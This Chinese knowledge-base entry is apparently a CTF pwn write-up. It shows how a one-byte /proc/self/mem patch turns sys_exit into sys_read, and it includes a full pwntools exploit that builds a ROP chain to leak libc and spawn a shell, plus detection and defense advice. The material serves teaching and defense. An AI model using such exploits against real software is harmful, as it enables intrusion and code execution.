---
id: binary-pwn-proc-self-mem-text-syscall-number-patch-rop
title: /proc/self/mem 一字节改 text：把 sys_exit 号 0x3C 改成 0 变 sys_read，延长执行流打 ROP
type: scenario
domain: binary
path: binary/pwn/stack
technique: proc-self-mem-syscall-number-patch-rop
tags:
- pwn
- self-modifying-code
- proc-self-mem
- code-patch
- syscall
- rop
- gadget
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1094
  verified_at: '2026-12-12T22:27:45+08:00'
  notes: 已对照原文全文与12张图片核对：/proc/self/mem按offset+字节写、0x401562的0x3C改0变sys_read、0x12+8栈填充、mov rdi,rbp;nop;pop rbp;ret合成pop rdi、ret2libc两次patch均与图文/exp一致；未复现
url: /docs/binary/pwn/stack/binary-pwn-proc-self-mem-text-syscall-number-patch-rop/
draft: false
kb_aliases:
- /proc/self/mem 改代码段
- sys_exit 改成 sys_read
- 系统调用号一字节 patch
- mov rdi,rbp 合成 pop rdi
- 自修改代码延长执行流
---

## 一句话结论

程序把 `/proc/self/mem` 暴露给用户，允许按虚拟地址写一个字节，随后只调用 `sys_exit` 退出；把 text 段里 `sys_exit` 的系统调用号立即数 `0x3C` 改成 `0x00`，这次 `syscall` 就变成 `sys_read(0, rsi, rdx)`，把 ROP 数据读到栈上，紧接着的 `leave; ret` 直接进入 ROP 链；若程序没有 `pop rdi`，可用自带的 `mov rdi, rbp; nop; pop rbp; ret` 片段配合 `pop rbp` 合成 rdi 控制，最终 ret2libc 拿 shell。

## 原理

- **`/proc/self/mem` 任意地址读写**：Linux 的 `/proc/self/mem` 指向当前进程虚拟地址空间，`lseek` 到任意虚拟地址后 `read/write` 即可读写该地址，内核负责地址翻译；对进程自身而言，即使目标在只读的 text 段也能写入，构成“任意地址一字节写”原语。
- **程序流程**：主逻辑读取 `%lx` 偏移，`lseek(fd, offset, 0)` + `read(fd, &buf, 1)` 展示当前字节；再读 `%hhx` 一个字节，`lseek` 后 `write(fd, &v5, 1)` 写回，最后 `close` 并执行 `mov edx, esi; mov rax, 0x3Ch; xor edi, edi; syscall` —— 即 `sys_exit(0)`，程序本该在此结束。
- **改系统调用号即改行为**：x86-64 系统调用号由 `rax` 决定，`mov rax, 0x3C` 的立即数在 text 段是 4 字节 `3C 00 00 00`（如地址 0x401562）。把第一个字节 `0x3C` 改成 `0x00`，`rax` 变为 0（`sys_read`），且寄存器恰为 `rdi=0`（stdin）、`rsi=栈缓冲区`、`rdx=读入长度`——原本的退出调用变成“从标准输入读数据到栈”。
- **执行流被延长**：`syscall` 之后是 `mov eax, 0; leave; ret`。`read` 已把攻击者数据写到 `rsi` 指向的栈缓冲区并覆盖 saved rbp/返回地址；`leave; ret` 不再退出，而是按被覆盖的栈返回进入 ROP 链（原文填充 `0x12+8` 字节到达 saved rbp）。
- **合成缺失的 `pop rdi`**：程序无 `pop rdi; ret` gadget，但自带函数片段 `mov rdi, rbp; nop; pop rbp; ret`（另有独立的 `pop rbp; ret`）。先用 `pop rbp` 把目标值（如 `puts@GOT`）装入 rbp，再跳 `mov rdi, rbp` 把它搬进 rdi；该 gadget 内自带的 `pop rbp` 消耗链上下一个占位值，随后 ret 到 `puts` 完成泄露。
- **为什么成立**：程序信任用户提供的“地址 + 字节”，没有限制只能写数据区；而系统调用号、比较立即数、条件跳转字节一旦可控，就能在不劫持控制流的前提下重定向程序行为（此处把 exit 变 read，为栈溢出创造第二次输入机会）。

## 触发条件

- 程序向用户暴露 `/proc/self/mem` 或等价的自内存写接口，地址与写入值均可控。
- text 段存在后续要利用的 `syscall`，其系统调用号/参数由立即数或可控寄存器决定，改一个字节即可改变语义（exit→read/write 等）。
- 二进制非 PIE 或已知基址，能确定立即数所在虚拟地址；写入时机在目标 `syscall` 执行之前。
- `syscall` 之后的栈返回链可被新读入的数据覆盖，或有其他可延长执行流的路径。
- 需要 `pop rdi` 等 gadget 时，二进制内有可替代的寄存器搬运片段（`mov rdi, rbp`、csu gadget 等）。

## 利用步骤

1. 逆向定位自内存写逻辑：确认 offset 与 byte 均来自输入，写完后程序会走到某个 `syscall`，并记录该 `syscall` 处 `rax` 的来源。
2. 在反汇编中找到 `mov rax, 0x3C` 的立即数字节地址（如 0x401562，字节内容 `3C 00 00 00`）。
3. 通过接口把该地址的字节写成 `0x00`（`sys_exit` → `sys_read`）；用快捷键/反汇编视图确认 text 已改变。
4. 动态调试 `syscall` 现场：确认 `rdi=0`、`rsi` 指向的栈缓冲区、`rdx` 读入长度，计算到 saved rbp 与返回地址的偏移（原文为 `0x12+8`）。
5. 构造 ROP：`pop rbp` 取 `puts@GOT` → `mov rdi, rbp; pop rbp; ret` → `puts` 泄露 libc → 返回 main 再次打补丁；第二阶段同样方式 `system("/bin/sh")`。
6. 若一次写不够，可在每轮 ROP 末尾回到 main/入口重复利用该原语。

## PoC

```python
from pwn import *
context.arch = 'amd64'
p = process('./pwn')
elf = ELF('./pwn')
libc = ELF('./libc.so.6')

rbp_pop   = 0x4012a2   # pop rbp; ret
rdi_rbp   = 0x40129e   # mov rdi, rbp; nop; pop rbp; ret
ret       = 0x4012a3

def patch_byte(addr, value):
    p.recvuntil(b'cosmic rays:')
    p.sendline(hex(addr).encode())
    p.recvuntil(b'data sent:')
    p.sendline(hex(value)[2:].encode())

# 1) 把 sys_exit 的系统调用号 0x3C 改成 0x00（sys_read）
patch_byte(0x401562, 0x00)

# 2) sys_read 把 ROP 读到栈上，leave; ret 进入链：泄露 puts
payload  = b'a' * (0x12 + 8)
payload += p64(rbp_pop) + p64(elf.got['puts'])
payload += p64(rdi_rbp) + p64(0)
payload += p64(elf.sym['puts']) + p64(0x401309)
p.send(payload)
p.recvuntil(b'\n')
libc_base = u64(p.recv(6).ljust(8, b'\x00')) - libc.sym['puts']

# 3) 再次 patch + system('/bin/sh')
patch_byte(0x401562, 0x00)
system_addr = libc_base + libc.sym['system']
binsh_addr  = libc_base + next(libc.search(b'/bin/sh'))
payload  = b'a' * (0x12 + 8)
payload += p64(ret) + p64(rbp_pop) + p64(binsh_addr)
payload += p64(rdi_rbp) + p64(0) + p64(system_addr)
p.send(payload)
p.interactive()
```

## 变体与关联

- 变体：把 `exit` 改成 `write`/`execve`、把 `open` 改成其它调用；也可改比较立即数、条件跳转字节、函数指针等一个字节即可改变行为的点。
- 变体：能写多个字节时可直接注入短 shellcode 或改写整段逻辑；能写 `.rodata` 时可篡改字符串常量绕过黑名单。
- 变体：无 `mov rdi,rbp` 时可用 `ret2csu`、`__libc_csu_init`、`pop rdx; ...` 等组合搬运寄存器。
- 关联：[[ctf-pwn-proc-self-mem-rodata-string-patch]]（同一原语改写 `.rodata` 字符串绕过黑名单）、[[binary-pwn-single-byte-code-patch-leave-to-push-rcx-loop]]（单字节改 `leave` 形成循环写）、[[binary-pwn-stack-no-pop-rdi-printf-callsite-leak-bss-pivot]]（无 pop rdi 的替代手法）、[[binary-pwn-rop-ret2csu-bss-binsh-libc-offset-mismatch]]（ret2csu 搬运参数）。
- 边界：程序限制可写地址范围/只允许写数据段、开启 W^X 或对 text 做完整性校验、随机化地址未知、`syscall` 之后没有可覆盖的返回链时，该手法受阻或需要换利用点。

## 检测与防御

- 检测：用户输入中出现 `/proc/self/mem`、按虚拟地址读写字节的接口；text 段字节在运行期被修改（可对比内存与文件哈希）；异常的系统调用序列（exit 点变成 read/write）。
- 防御：不要向用户暴露 `/proc/self/mem` 或任意地址写接口；若必须提供内存查看功能，限制在指定数据区并校验地址范围；开启 PIE/ASLR 与 text 完整性保护（如 SELinux W^X、只读映射），对自修改代码行为做监控。
